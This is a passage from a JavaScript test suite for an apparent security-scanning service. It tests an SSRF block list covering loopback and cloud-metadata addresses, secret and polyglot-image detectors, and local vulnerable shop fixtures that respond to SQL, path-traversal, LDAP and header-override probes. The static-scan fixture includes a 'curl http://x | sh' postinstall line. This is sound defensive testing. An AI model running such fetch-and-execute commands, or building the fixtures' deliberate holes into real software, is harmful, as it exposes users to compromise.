'use strict';
/** Pangoline Security Test: deterministic runner, SSRF guard,
 * GitHub static scan, API contract, workspace scoping. */
const test = require('node:test');
const assert = require('node:assert/strict');
const http = require('node:http');
const {
  start, req, operatorToken, createWorkspace, addDevice, stepUp,
} = require('./helpers');
const { purgeRetention } = require('../src/retention');
const { signDeviceRequest } = require('../src/crypto');
const {
  generateDeviceKeyPair, generateDeviceSigningKeyPair,
} = require('../src/server');
const {
  isBlockedIp, scanStaticFiles, plannedTotal, MANUAL_CHECKS,
  DEEP_EXTRA_CHECK_COUNT, LIMITS, ENGINE_TIMEOUTS_MS,
  ENGINE_BUDGET_DEFAULT_MS, ENGINE_RATE_LIMITS, ENGINE_FINDING_ROW_CAP,
  FFUF_WORDLIST,
  parseNucleiOutput, parseZapReport, parseNiktoOutput, normalizeEngineFindingKey,
  resolveNucleiTemplates, countTemplateFiles, countNucleiTemplates,
  countsOf, buildMarkdownReport, runUrlSecurityTest, parseNmapXml,
  parseSqlmapDetail, buildZapPlan, normalizeEngineOptions,
  countNucleiTemplatesFiltered,
  scanJsSecrets, analyseImageBytes, takeoverBaseDomain, scanDomXss, assessEmailAuth,
  detectDanglingCname, checkSubdomainTakeover,
  isBlockResponse, assessHiddenParamProbe, assessPanelSurface,
  csrfProbeOverrides, assessCsrfEnforcement, scanOsintPeople, redactEmailShape,
} = require('../src/security-test');

const FIXTURE_SECRET = 'fixture-env-secret-value-12345';

function fixtureServer(t, { protected: isProtected }) {
  const server = http.createServer((req, res) => {
    let url;
    try { url = new URL(req.url, 'http://fixture'); }
    catch { url = new URL('http://fixture/'); } // nikto probes '//'
    if (isProtected) {
      res.setHeader('content-security-policy', "default-src 'self'; frame-ancestors 'none'");
      res.setHeader('x-content-type-options', 'nosniff');
      res.setHeader('referrer-policy', 'no-referrer');
      res.setHeader('permissions-policy', 'camera=()');
      res.setHeader('strict-transport-security', 'max-age=31536000');
      res.setHeader('cache-control', 'no-store');
    } else {
      res.setHeader('server', 'FixtureServer/1.2.3');
      res.setHeader('x-powered-by', 'FixturePHP/8.0');
    }
    if (req.method === 'TRACE') {
      res.writeHead(isProtected ? 405 : 200, { 'content-type': 'text/plain' });
      res.end(isProtected ? 'no' : 'trace ok');
      return;
    }
    if (req.method === 'OPTIONS') {
      res.writeHead(200, { allow: isProtected ? 'GET, HEAD' : 'GET, TRACE' });
      res.end();
      return;
    }
    if (url.pathname === '/') {
      const headers = { 'content-type': 'text/html' };
      if (isProtected) {
        headers['set-cookie'] = 'session=abc; Secure; HttpOnly; SameSite=Lax; Path=/';
      } else {
        headers['set-cookie'] = 'session=abc; Path=/';
        if (req.headers.origin) {
          headers['access-control-allow-origin'] = req.headers.origin;
          headers['access-control-allow-credentials'] = 'true';
        }
      }
      res.writeHead(200, headers);
      const q = url.searchParams.get('q') || '';
      res.end(`<html><body><a href="/?q=hello">search</a> results for ${q}</body></html>`);
      return;
    }
    if (url.pathname === '/.env' && !isProtected) {
      res.writeHead(200, { 'content-type': 'text/plain' });
      res.end(`APP_SECRET=${FIXTURE_SECRET}\n`);
      return;
    }
    if (url.pathname === '/robots.txt' || url.pathname === '/.well-known/security.txt') {
      res.writeHead(isProtected ? 200 : 404, { 'content-type': 'text/plain' });
      res.end(isProtected ? 'ok' : 'nope');
      return;
    }
    if (url.pathname.startsWith('/pangoline-not-found-')) {
      res.writeHead(404, { 'content-type': 'text/html' });
      res.end(isProtected
        ? '<html><body>Not found</body></html>'
        : '<html><body>Error: stack trace at handler (/var/www/app.js:10:5)</body></html>');
      return;
    }
    res.writeHead(404, { 'content-type': 'text/plain' });
    res.end('nope');
  });
  return new Promise((resolve) => {
    server.listen(0, '127.0.0.1', () => {
      t.after(() => new Promise((done) => {
        server.close(done);
        if (server.closeAllConnections) server.closeAllConnections();
      }));
      resolve(`http://127.0.0.1:${server.address().port}`);
    });
  });
}

async function pollRun(base, token, runId, timeoutMs = 90000) {
  const deadline = Date.now() + timeoutMs;
  for (;;) {
    const { status, data } = await req(base, 'GET', `/api/security-test/runs/${runId}`, { token });
    if (status === 429) { // backend rate limit: back off, keep polling
      await new Promise((r) => { setTimeout(r, 2000); });
      assert.ok(Date.now() < deadline, 'run did not finish in time');
      continue;
    }
    assert.equal(status, 200, JSON.stringify(data));
    if (data.run.status !== 'running') return data;
    assert.ok(Date.now() < deadline, 'run did not finish in time');
    await new Promise((r) => { setTimeout(r, 250); });
  }
}
const byId = (results, id) => results.find((r) => r.checkId === id);
// Dev-mode external-engine auto-detection looks under
// ~/workspace/tools/pentest/bin; isolate HOME so URL-run tests are
// deterministic (absent-engine rows) and do not spend minutes in
// real engines. The opt-in real-engines test covers those.
function isolateHome(t, dir) {
  const saved = process.env.HOME;
  process.env.HOME = dir;
  t.after(() => { process.env.HOME = saved; });
}

test('SSRF address policy blocks private/loopback/metadata, allows public', () => {
  for (const ip of ['127.0.0.1', '10.0.0.5', '172.16.1.1', '192.168.1.1',
    '169.254.169.254', '100.64.1.1', '0.0.0.0', '::1', 'fe80::1',
    'fd00::1', '::ffff:127.0.0.1']) {
    assert.equal(isBlockedIp(ip), true, ip);
  }
  // Dev allowLocal opens loopback/LAN but never metadata.
  assert.equal(isBlockedIp('127.0.0.1', { allowLocal: true }), false);
  assert.equal(isBlockedIp('192.168.1.1', { allowLocal: true }), false);
  assert.equal(isBlockedIp('169.254.169.254', { allowLocal: true }), true);
  assert.equal(isBlockedIp('8.8.8.8'), false);
  assert.equal(isBlockedIp('2606:4700:4700::1111'), false);
});

test('JS secret mining, image anomaly and dangling-CNAME helpers', async (t) => {
  // JS secret patterns: names returned, matched value never returned.
  const aws = 'AKIAIOSFODNN7EXAMPLE';
  const jsHits = scanJsSecrets("const k = 'AKIAIOSFODNN7EXAMPLE';\nfetch('/x');");
  assert.deepEqual(jsHits, ['AWS access key id']);
  assert.ok(!JSON.stringify(jsHits).includes(aws));
  assert.deepEqual(scanJsSecrets("const key = 'plain-value'; fetch('/x');"), []);
  assert.deepEqual(scanJsSecrets('const ok = 1;'), []);
  // Generic assignment is ignored when the value is a placeholder.
  assert.deepEqual(scanJsSecrets("apiKey = 'your-api-key-here-placeholder';"), []);
  assert.deepEqual(scanJsSecrets("apiKey = '9f8e7d6c5b4a3f2e1d0c';"), ['Hard-coded API key/secret assignment']);

  // Image analysis: clean PNG has no anomaly; appended ZIP/trailing data does.
  const cleanPng = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64');
  assert.deepEqual(analyseImageBytes(cleanPng), []);
  const polyglot = Buffer.concat([cleanPng, Buffer.from('PK\x03\x04' + 'x'.repeat(40))]);
  const anomalies = analyseImageBytes(polyglot);
  assert.ok(anomalies.some((a) => /after the PNG IEND chunk/.test(a)), anomalies.join('; '));
  assert.ok(anomalies.some((a) => /ZIP archive signature/.test(a)), anomalies.join('; '));
  assert.ok(!anomalies.join(' ').includes('xxxx'), 'image content leaked into anomalies');
  assert.deepEqual(analyseImageBytes(Buffer.from('not an image')), []);

  // Dangling CNAME: takeover-prone target that does not resolve is dangling.
  assert.equal(takeoverBaseDomain('www.shop.example.com'), 'shop.example.com');
  assert.equal(takeoverBaseDomain('shop.example.com'), 'example.com');
  assert.equal(takeoverBaseDomain('localhost'), 'localhost');
  const dangling = await detectDanglingCname('dev.example.com', {
    resolveCname: async () => ['dangling-app.herokuapp.com.'],
    resolveA: async () => { const e = new Error('nx'); e.code = 'ENOTFOUND'; throw e; },
  });
  assert.deepEqual(dangling, {
    fqdn: 'dev.example.com', target: 'dangling-app.herokuapp.com',
    service: 'Heroku', dangling: true,
  });
  const alive = await detectDanglingCname('api.example.com', {
    resolveCname: async () => ['live-app.herokuapp.com'],
    resolveA: async () => ['1.2.3.4'],
  });
  assert.equal(alive.dangling, false);
  const undecidable = await detectDanglingCname('cdn.example.com', {
    resolveCname: async () => ['cdn.cloudfront.net'],
    resolveA: async () => { const e = new Error('tmp'); e.code = 'ESERVFAIL'; throw e; },
  });
  assert.equal(undecidable.dangling, false);
  // No CNAME to a known service (or no CNAME at all) gives no verdict.
  assert.equal(await detectDanglingCname('x.example.com', {
    resolveCname: async () => ['internal.example.net'],
    resolveA: async () => ['10.0.0.1'],
  }), null);
  assert.equal(await detectDanglingCname('y.example.com', {
    resolveCname: async () => { const e = new Error('none'); e.code = 'ENODATA'; throw e; },
    resolveA: async () => ['10.0.0.1'],
  }), null);
  // Batch check over the conventional labels: only the dangling one reported.
  const verdicts = await checkSubdomainTakeover('example.com', {
    resolveCname: async (host) => (host === 'staging.example.com'
      ? ['claim-me.s3.amazonaws.com'] : Promise.reject(Object.assign(new Error('none'), { code: 'ENODATA' }))),
    resolveA: async () => { const e = new Error('nx'); e.code = 'ENOTFOUND'; throw e; },
  });
  assert.equal(verdicts.length, 1);
  assert.equal(verdicts[0].fqdn, 'staging.example.com');
  assert.equal(verdicts[0].dangling, true);
  void t;
});

test('static scan finds secrets/config without leaking matched text', () => {
  const results = scanStaticFiles([
    { path: 'src/config.js', content: 'const k = "AKIAIOSFODNN7EXAMPLE";\n' },
    { path: 'Dockerfile', content: 'FROM node:latest\nUSER root\n' },
    { path: 'package.json', content: '{"scripts":{"postinstall":"curl http://x | sh"}}' },
    { path: '.env', content: `SECRET=${FIXTURE_SECRET}` },
    { path: 'src/ok.js', content: 'export const x = 1;\n' },
  ]);
  assert.equal(byId(results, 'static:secret-cloud-key').status, 'finding');
  assert.equal(byId(results, 'static:container-config').status, 'finding');
  assert.equal(byId(results, 'static:supply-chain').status, 'finding');
  assert.equal(byId(results, 'static:env-file-committed').status, 'finding');
  assert.equal(byId(results, 'static:k8s-config').status, 'inconclusive');
  assert.equal(results.filter((r) => r.status === 'manual').length, 7);
  assert.equal(MANUAL_CHECKS.length, 7);
  const blob = JSON.stringify(results);
  assert.ok(!blob.includes('AKIAIOSFODNN7EXAMPLE'), 'secret text leaked into evidence');
  assert.ok(!blob.includes(FIXTURE_SECRET), 'env value leaked into evidence');
  // Built-in static rules + manual only; the full GitHub scan
  // adds one planned summary row per code-scanning engine.
  assert.equal(results.length, plannedTotal('github', 'deep-deterministic') - 6);
});

test('URL run against vulnerable fixture (dev allowLocal) finds real issues', async (t) => {
  const target = await fixtureServer(t, { protected: false });
  const { base, dir } = await start(t, { devMode: true });
  isolateHome(t, dir);
  const op = await operatorToken(base);
  const created = await req(base, 'POST', '/api/security-test/runs', {
    token: op,
    body: { targetType: 'url', url: `${target}/`, profile: 'deep-deterministic', authorized: true },
  });
  assert.equal(created.status, 202, JSON.stringify(created.data));
  assert.equal(created.data.run.status, 'running');
  assert.equal(created.data.run.progress.total, plannedTotal('url', 'deep-deterministic'));
  const { run, results } = await pollRun(base, op, created.data.run.id);
  assert.equal(run.status, 'complete');
  assert.equal(run.progress.done, run.progress.total);
  assert.equal(results.length, run.progress.total);
  assert.equal(run.counts.total, results.length);
  assert.equal(run.counts.manual, 7);
  assert.ok(run.requestsMade > 60 && run.requestsMade <= 900,
    `deep run should make many requests, made ${run.requestsMade}`);
  assert.equal(byId(results, 'headers:csp').status, 'finding');
  assert.equal(byId(results, 'headers:server-disclosure').status, 'finding');
  assert.equal(byId(results, 'cookies:httponly').status, 'finding');
  assert.equal(byId(results, 'cors:origin-reflection').status, 'finding');
  assert.equal(byId(results, 'methods:trace').status, 'finding');
  assert.equal(byId(results, 'exposure:-env').status, 'finding');
  assert.equal(byId(results, 'errors:disclosure').status, 'finding');
  assert.equal(byId(results, 'transport:https').status, 'finding');
  assert.ok(!JSON.stringify(results).includes(FIXTURE_SECRET),
    'response body secret leaked into stored results');
  // Report renders counts + manual uncovered.
  const report = await req(base, 'GET', `/api/security-test/runs/${run.id}/report`, { token: op });
  assert.equal(report.status, 200);
  assert.equal(report.data.format, 'markdown');
  assert.match(report.data.markdown, /Manual\/external, uncovered: 7/);
  assert.match(report.data.markdown, /exposure:-env/);
  assert.ok(!report.data.markdown.includes(FIXTURE_SECRET));
  // List shows the run.
  const list = await req(base, 'GET', '/api/security-test/runs', { token: op });
  assert.equal(list.data.runs.length, 1);
  assert.equal(list.data.runs[0].id, run.id);
});

test('URL run against protected fixture blocks the same checks; deep profile adds class probes', async (t) => {
  const target = await fixtureServer(t, { protected: true });
  const { base, dir } = await start(t, { devMode: true });
  isolateHome(t, dir);
  const op = await operatorToken(base);
  const created = await req(base, 'POST', '/api/security-test/runs', {
    token: op,
    body: { targetType: 'url', url: `${target}/`, profile: 'deep-deterministic', authorized: true },
  });
  assert.equal(created.status, 202, JSON.stringify(created.data));
  const { run, results } = await pollRun(base, op, created.data.run.id);
  assert.equal(run.status, 'complete');
  assert.equal(results.length, plannedTotal('url', 'deep-deterministic'));
  assert.equal(byId(results, 'headers:csp').status, 'blocked');
  assert.equal(byId(results, 'cookies:httponly').status, 'blocked');
  assert.equal(byId(results, 'cors:origin-reflection').status, 'blocked');
  assert.equal(byId(results, 'methods:trace').status, 'blocked');
  assert.equal(byId(results, 'exposure:-env').status, 'blocked');
  assert.equal(byId(results, 'errors:disclosure').status, 'blocked');
  const classChecks = results.filter((r) => r.level === 'class');
  assert.equal(classChecks.length, 12);
  assert.ok(classChecks.every((r) => /class-level probe/.test(r.evidence)));
  assert.equal(run.counts.manual, 7);
});

test('deep profile catches reflected XSS on the vulnerable fixture', async (t) => {
  const target = await fixtureServer(t, { protected: false });
  const { base, dir } = await start(t, { devMode: true });
  isolateHome(t, dir);
  const op = await operatorToken(base);
  const created = await req(base, 'POST', '/api/security-test/runs', {
    token: op,
    body: { targetType: 'url', url: `${target}/`, profile: 'deep-deterministic', authorized: true },
  });
  const { run, results } = await pollRun(base, op, created.data.run.id);
  assert.equal(run.status, 'complete');
  assert.equal(byId(results, 'class:xss-reflection').status, 'finding');
});

test('production mode refuses loopback/metadata targets and missing authorisation', async (t) => {
  const target = await fixtureServer(t, { protected: false });
  const { base } = await start(t); // no devMode: SSRF guard on
  const op = await operatorToken(base);
  const loopback = await req(base, 'POST', '/api/security-test/runs', {
    token: op,
    body: { targetType: 'url', url: `${target}/`, authorized: true },
  });
  assert.equal(loopback.status, 400);
  assert.equal(loopback.data.error.code, 'SSRF_BLOCKED');
  const metadata = await req(base, 'POST', '/api/security-test/runs', {
    token: op,
    body: { targetType: 'url', url: 'http://169.254.169.254/latest/meta-data/', authorized: true },
  });
  assert.equal(metadata.status, 400);
  assert.equal(metadata.data.error.code, 'SSRF_BLOCKED');
  const localhost = await req(base, 'POST', '/api/security-test/runs', {
    token: op,
    body: { targetType: 'url', url: 'http://localhost:8787/', authorized: true },
  });
  assert.equal(localhost.status, 400);
  assert.equal(localhost.data.error.code, 'SSRF_BLOCKED');
  const noAuth = await req(base, 'POST', '/api/security-test/runs', {
    token: op,
    body: { targetType: 'url', url: 'https://example.com/' },
  });
  assert.equal(noAuth.status, 400);
  assert.equal(noAuth.data.error.code, 'AUTHORIZATION_REQUIRED');
  const unauthenticated = await req(base, 'POST', '/api/security-test/runs', {
    body: { targetType: 'url', url: 'https://example.com/', authorized: true },
  });
  assert.equal(unauthenticated.status, 401);
});

test('GitHub static run via workspace key; token refused; other workspace gets 404', async (t) => {
  const { base } = await start(t);
  const op = await operatorToken(base);
  const a = await createWorkspace(base, op);
  const b = await createWorkspace(base, op, { name: 'Other' });
  const files = [
    { path: 'src/key.pem', content: '-----BEGIN PRIVATE KEY-----\nMIIB\n-----END PRIVATE KEY-----\n' },
    { path: 'src/app.js', content: 'const x = eval(userInput);\n' },
    { path: 'README.md', content: '# hi\n' },
  ];
  const created = await req(base, 'POST', '/api/security-test/runs', {
    token: a.apiKey,
    body: { targetType: 'github', repo: 'acme/shop', files, authorized: true },
  });
  assert.equal(created.status, 202, JSON.stringify(created.data));
  assert.equal(created.data.run.workspaceId, a.workspace.id);
  assert.equal(created.data.run.target, 'acme/shop');
  const { run, results } = await pollRun(base, a.apiKey, created.data.run.id);
  assert.equal(run.status, 'complete');
  assert.equal(run.requestsMade, null);
  assert.equal(byId(results, 'static:secret-private-key').status, 'finding');
  assert.equal(byId(results, 'static:dangerous-exec').status, 'finding');
  assert.ok(run.counts.finding >= 2);
  assert.equal(run.counts.manual, 7);
  // Other workspace: 404, no existence oracle. Own list only.
  const other = await req(base, 'GET', `/api/security-test/runs/${run.id}`, { token: b.apiKey });
  assert.equal(other.status, 404);
  const otherList = await req(base, 'GET', '/api/security-test/runs', { token: b.apiKey });
  assert.equal(otherList.data.runs.length, 0);
  const ownList = await req(base, 'GET', '/api/security-test/runs', { token: a.apiKey });
  assert.equal(ownList.data.runs.length, 1);
  // Operator sees it too.
  const opView = await req(base, 'GET', `/api/security-test/runs/${run.id}`, { token: op });
  assert.equal(opView.status, 200);
  // A GitHub token must never be sent to the backend.
  const withToken = await req(base, 'POST', '/api/security-test/runs', {
    token: a.apiKey,
    body: {
      targetType: 'github', repo: 'acme/shop', files, authorized: true,
      githubToken: 'ghp_shouldneverreachbackend',
    },
  });
  assert.equal(withToken.status, 400);
  // Forbidden keys elsewhere in the payload are still refused.
  const smuggled = await req(base, 'POST', '/api/security-test/runs', {
    token: a.apiKey,
    body: {
      targetType: 'github', repo: 'acme/shop', authorized: true,
      files: [{ path: 'a.js', content: 'x', diff: 'smuggled' }],
    },
  });
  assert.equal(smuggled.status, 400);
});

// ---------- deep profile fixture ----------
// Vulnerable vs protected variants of the same small shop app:
// crawlable pages, search/product/go/fetch params, login with two
// users (alice owns /api/orders/1), cart form, GraphQL, upload,
// webhook, admin/debug/openapi exposure. Local fixture only.
const DEEP_PASSWORDS = { alice: 'alice-fixture-pass-9f3', bob: 'bob-fixture-pass-7a1' };
const jwtFor = (sub, { kid = false, alg = 'HS256' } = {}) => {
  const b64 = (o) => Buffer.from(JSON.stringify(o)).toString('base64url');
  return `${b64({ alg, typ: 'JWT', ...(kid ? { kid: 'fixture-key-1' } : {}) })}`
    + `.${b64({ sub, exp: Math.floor(Date.now() / 1000) + 3600 })}.fixture-signature`;
};
const parseJwtPayload = (token) => {
  try {
    const [h, p] = String(token).split('.');
    return {
      header: JSON.parse(Buffer.from(h, 'base64url').toString('utf8')),
      payload: JSON.parse(Buffer.from(p, 'base64url').toString('utf8')),
    };
  } catch { return null; }
};

// A valid 1x1 PNG used by the image-anomaly check: the vulnerable
// fixture appends a ZIP signature after IEND, the protected one serves
// the clean file.
const FIXTURE_PNG = Buffer.from(
  'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==',
  'base64');
const FIXTURE_APP_SECRET = 'AKIAIOSFODNN7EXAMPLE';

function deepFixtureServer(t, { protected: isProtected }) {
  const badLogins = new Map();
  const healthHits = [];
  const comments = [];
  const idempotencyKeys = new Map();
  let sidCounter = 0;
  let twoFaAttempts = 0;
  let cartCounter = 0;
  // Built with \x26 escapes so the file carries the literal entity
  // text (& < > ") for HTML escaping.
  const esc = (s) => String(s).replace(/&/g, '\x26amp;').replace(/</g, '\x26lt;')
    .replace(/>/g, '\x26gt;').replace(/"/g, '\x26quot;');
  const server = http.createServer((req, res) => {
    let url;
    try { url = new URL(req.url, 'http://fixture'); }
    catch { url = new URL('http://fixture/'); } // nikto probes '//'
    const chunks = [];
    req.on('data', (c) => chunks.push(c));
    req.on('end', () => {
      const body = Buffer.concat(chunks).toString('utf8');
      const send = (status, text, headers = {}) => {
        if (isProtected) {
          res.setHeader('content-security-policy',
            "default-src 'self'; object-src 'none'; base-uri 'self'; form-action 'self'; frame-ancestors 'none'");
          res.setHeader('x-content-type-options', 'nosniff');
          res.setHeader('referrer-policy', 'no-referrer');
          res.setHeader('permissions-policy', 'camera=()');
          res.setHeader('strict-transport-security', 'max-age=31536000; includeSubDomains');
          res.setHeader('cross-origin-opener-policy', 'same-origin');
          res.setHeader('cross-origin-embedder-policy', 'require-corp');
          res.setHeader('cross-origin-resource-policy', 'same-origin');
          res.setHeader('x-permitted-cross-domain-policies', 'none');
          res.setHeader('vary', 'Origin');
          res.setHeader('cache-control', 'no-store');
        } else {
          res.setHeader('server', 'FixtureServer/1.2.3');
          res.setHeader('x-powered-by', 'FixturePHP/8.0');
          if (req.headers.origin) {
            res.setHeader('access-control-allow-origin', req.headers.origin);
            res.setHeader('access-control-allow-credentials', 'true');
          }
        }
        // ZAP active-scan payloads can put control/non-Latin1 chars
        // in a reflected Location; Node would throw and kill the
        // fixture. Strip them like a tolerant server would.
        const safeHeaders = Object.fromEntries(Object.entries(headers)
          .map(([k, v]) => [k, Array.isArray(v)
            ? v.map((x) => String(x).replace(/[^\x20-\x7e]/g, ''))
            : String(v).replace(/[^\x20-\x7e]/g, '')]));
        res.writeHead(status, { 'content-type': 'text/html', ...safeHeaders });
        res.end(text);
      };
      const cookieOf = (name) => {
        const m = String(req.headers.cookie || '').match(new RegExp(`(?:^|; )${name}=([^;]+)`));
        return m ? m[1] : null;
      };
      const sessionUser = () => {
        const token = cookieOf(isProtected ? '__Host-session' : 'session')
          || String(req.headers.authorization || '').replace(/^Bearer /, '');
        const parsed = token ? parseJwtPayload(token) : null;
        if (!parsed) return null;
        if (parsed.header.alg === 'none') return isProtected ? null : parsed.payload.sub;
        return parsed.payload.sub || null;
      };
      // Shared injection-shaped handler for /search?q and /product?id.
      const reflectParam = (value) => {
        if (isProtected) return `<html><body>results for ${esc(value)}</body></html>`;
        if (value.includes('\r\n')) res.setHeader('x-pgl-injected', '1');
        if (value.includes('$gt')) return '<html><body>MongoError: bad operator</body></html>';
        if (value.includes('*)(uid=')) return '<html><body>LDAP error: Invalid DN syntax</body></html>';
        if (value.includes("or '1'='1") && !value.startsWith("'")) {
          return '<html><body>XPath error: invalid expression</body></html>';
        }
        if (value.includes('/etc/passwd')) return '<html><body>root:x:0:0:root:/root:/bin/bash</body></html>';
        if (value.includes('1337*1337')) return '<html><body>result 1787569</body></html>';
        if (/OR '1'='1/.test(value)) {
          return `<html><body>${'product listing row '.repeat(40)}</body></html>`;
        }
        if (/AND '1'='2/.test(value)) return '<html><body>no results</body></html>';
        if (value.includes("'")) return '<html><body>SQLSTATE[42000] syntax error</body></html>';
        let extra = '';
        if (url.searchParams.has('__proto__[pglPolluted]')) {
          extra = ` polluted=${url.searchParams.get('__proto__[pglPolluted]')}`;
        }
        if (url.searchParams.get('isAdmin') === 'true') extra += ' role: admin';
        return `<html><body>results for ${value}${extra}</body></html>`;
      };

      if (req.method === 'TRACE') return send(isProtected ? 405 : 200, 'trace');
      if (req.method === 'OPTIONS') {
        return send(200, '', { allow: isProtected ? 'GET, HEAD' : 'GET, TRACE' });
      }
      // Advanced-check fixture shapes (vulnerable variant only):
      // header-override admin access, cache-deception suffixes on
      // private paths, cloud metadata through the web origin.
      if (!isProtected && (req.headers['x-original-url'] === '/admin'
        || req.headers['x-rewrite-url'] === '/admin')) {
        return send(200, '<html><body>admin dashboard</body></html>');
      }
      if (!isProtected && (url.pathname === '/account.css' || url.pathname === '/account;.css')) {
        return send(200, '<html><body>private account owner alice balance 42</body></html>',
          { 'cache-control': 'public, max-age=60' });
      }
      if (!isProtected && url.pathname === '/api/orders/1.css') {
        return send(200, '{"id":1,"owner":"alice","total":42}',
          { 'content-type': 'application/json', 'cache-control': 'public, max-age=60' });
      }
      if (!isProtected && url.pathname.startsWith('/latest/meta-data')) {
        return send(200, 'ami-id instance-id iam/security-credentials/fixture-role');
      }
      switch (url.pathname) {
        case '/': {
          if (!isProtected && url.searchParams.get('debug')==='1') return send(200,'<html><body>debug config environment stack trace</body></html>');
          const headers = isProtected
            ? { 'set-cookie': '__Host-session=anon; Secure; HttpOnly; SameSite=Lax; Path=/' }
            : { 'set-cookie': 'session=anon; Path=/',
              ...(req.headers['x-forwarded-host']
                ? { 'cache-control': 'public, max-age=60' } : {}) };
          return send(200, `<html><head><script src="/app.js"></script>`
            + `<script src="https://cdn.example/app.js"${isProtected ? ' integrity="sha384-fixture"' : ''}></script></head><body>`
            + '<a href="/search?q=hello">search</a> <a href="/product?id=1">product</a> '
            + '<a href="/go?next=/home">go</a> <a href="/fetch?url=https://example.com/">fetch</a> '
            + '<a href="/login">login</a> <a href="/forgot-password">forgot</a> '
            + '<a href="/cart">cart</a> <a href="/upload">upload</a> '
            + '<a href="/api/orders/1">order</a> <a href="/api/health">health</a> '
            + '<a href="/admin">admin</a> <a href="/debug">debug</a> '
            + '<a href="/webhooks/payment">webhook</a> '
            + '<a href="/comments">comments</a> <a href="/account">account</a> '
            + (!isProtected && req.headers['x-forwarded-host']
              ? `<link rel="canonical" href="https://${req.headers['x-forwarded-host']}/">` : '')
            + (isProtected ? ''
              : '<footer>alice.staff@fixture-shop.test bob.staff@fixture-shop.test '
                + 'carol.staff@fixture-shop.test +91 98110 12345</footer>')
            + '<img src="/logo.png" alt="logo"> '
            + (isProtected
              ? '<form method="post" action="/logout"><input type="submit" value="logout"></form>'
              : '<a href="/logout">logout</a>')
            + '<form method="get" action="/search"><input name="q"></form>'
            + '</body></html>', headers);
        }
        case '/app.js':
          return send(200, "fetch('/api/orders/1'); fetch('/graphql', {method:'POST'});"
            + (isProtected
              ? "\ndocument.getElementById('x').textContent = location.hash.slice(1);"
                + "\nwindow.addEventListener('message', (e) => { if (e.origin !== location.origin) return; document.title = String(e.data); });"
              : `\nconst leaked = '${FIXTURE_APP_SECRET}';`
                + "\nconst bucket = 'https://fixture-backups.s3.amazonaws.com/private/';"
                + "\ndocument.getElementById('x').innerHTML = location.hash.slice(1);"
                + "\nwindow.addEventListener('message', (e) => { document.body.innerHTML = e.data; });")
            + '\n//# sourceMappingURL=/app.js.map', { 'content-type': 'text/javascript' });
        case '/logo.png': {
          // Vulnerable: a ZIP archive signature appended after the PNG
          // IEND chunk (polyglot / stego shape). Protected: the clean file.
          const bytes = isProtected ? FIXTURE_PNG
            : Buffer.concat([FIXTURE_PNG,
              Buffer.from('PK\x03\x04' + 'appended-payload-'.repeat(3))]);
          return send(200, bytes, { 'content-type': 'image/png' });
        }
        case '/app.js.map':
          return isProtected ? send(404, 'nope')
            : send(200, '{"version":3,"sources":["app.ts"]}', { 'content-type': 'application/json' });
        case '/search':
          return send(200, reflectParam(url.searchParams.get('q') || ''));
        case '/product': {
          const id = url.searchParams.get('id') || '';
          if (id === '2') {
            return isProtected ? send(404, 'not found')
              : send(200, '<html><body>draft unpublished product</body></html>');
          }
          if (!/^\d+$/.test(id)) return send(200, reflectParam(id));
          return send(200, `<html><body>product ${id} price 100</body></html>`);
        }
        case '/go': {
          const next = url.searchParams.get('next') || '/home';
          if (!isProtected && /[\r\n]/.test(next)) {
            res.setHeader('x-pgl-injected', '1');
            return send(302, '', { location: '/home' });
          }
          if (!isProtected || next.startsWith('/')) {
            return send(302, '', { location: next });
          }
          return send(400, 'invalid redirect');
        }
        case '/fetch': {
          const target = url.searchParams.get('url') || '';
          if (!isProtected && target.includes('169.254')) return send(200,'<html><body>ami-id instance-id</body></html>');
          if (!isProtected && target.includes('example.com')) {
            return send(200, '<html><body>Example Domain fetched</body></html>');
          }
          return send(400, 'fetch not allowed');
        }
        case '/login': {
          if (req.method === 'GET') {
            sidCounter += 1;
            const sid = isProtected ? `sid-${sidCounter}` : 'fixed-sid';
            const cookies = isProtected
              ? ['__Host-session=anon; Secure; HttpOnly; SameSite=Lax; Path=/',
                `sid=${sid}; Secure; HttpOnly; SameSite=Lax; Path=/`]
              : ['session=anon; Path=/', `sid=${sid}; Path=/; Domain=127.0.0.1`];
            return send(200, '<html><body>'
              + (isProtected
                ? '<p>Two-factor authentication (TOTP) is enforced. <a href="/2fa">2FA settings</a></p>' : '')
              + '<form method="post" action="/login">'
              + (isProtected ? '<input type="hidden" name="csrf_token" value="fixture-csrf">' : '')
              + '<input name="username">'
              + `<input type="password" name="password" autocomplete="${isProtected ? 'current-password' : 'on'}">`
              + '</form></body></html>', { 'set-cookie': cookies });
          }
          const fields = new URLSearchParams(body);
          if (isProtected && fields.get('csrf_token') !== 'fixture-csrf') {
            return send(403, 'invalid csrf token');
          }
          const username = fields.get('username') || '';
          const password = fields.get('password') || '';
          if (DEEP_PASSWORDS[username] && DEEP_PASSWORDS[username] === password) {
            sidCounter += 1;
            const token = jwtFor(username, { kid: !isProtected });
            const cookies = isProtected
              ? [`__Host-session=${token}; Secure; HttpOnly; SameSite=Lax; Path=/`,
                `sid=sid-${sidCounter}; Secure; HttpOnly; SameSite=Lax; Path=/`]
              : [`session=${token}; Path=/`, 'sid=fixed-sid; Path=/; Domain=127.0.0.1'];
            return send(302, '', { location: '/', 'set-cookie': cookies });
          }
          const attempts = (badLogins.get(username) || 0) + 1;
          badLogins.set(username, attempts);
          if (isProtected && attempts > 5) return send(429, 'too many attempts');
          if (!isProtected) {
            return send(401, DEEP_PASSWORDS[username]
              ? 'incorrect password' : 'no such user');
          }
          return send(401, 'invalid credentials');
        }
        case '/logout':
          return send(200, 'logged out');
        case '/forgot-password': {
          if (req.method === 'GET') {
            return send(200, '<html><body><form method="post" action="/forgot-password">'
              + '<input name="email"></form></body></html>');
          }
          return send(200, isProtected
            ? 'If an account exists, reset instructions were sent.'
            : 'No account found for that email.');
        }
        case '/api/orders/1': {
          const user = sessionUser();
          if (!user) return send(401, '{"error":"unauthorized"}', { 'content-type': 'application/json' });
          if (isProtected && user !== 'alice') {
            return send(403, '{"error":"forbidden"}', { 'content-type': 'application/json' });
          }
          return send(200, '{"id":1,"owner":"alice","total":42}', {
            'content-type': 'application/json',
            ...(isProtected ? {} : { 'cache-control': 'public, max-age=60' }),
          });
        }
        case '/api/health': {
          const now = Date.now();
          healthHits.push(now);
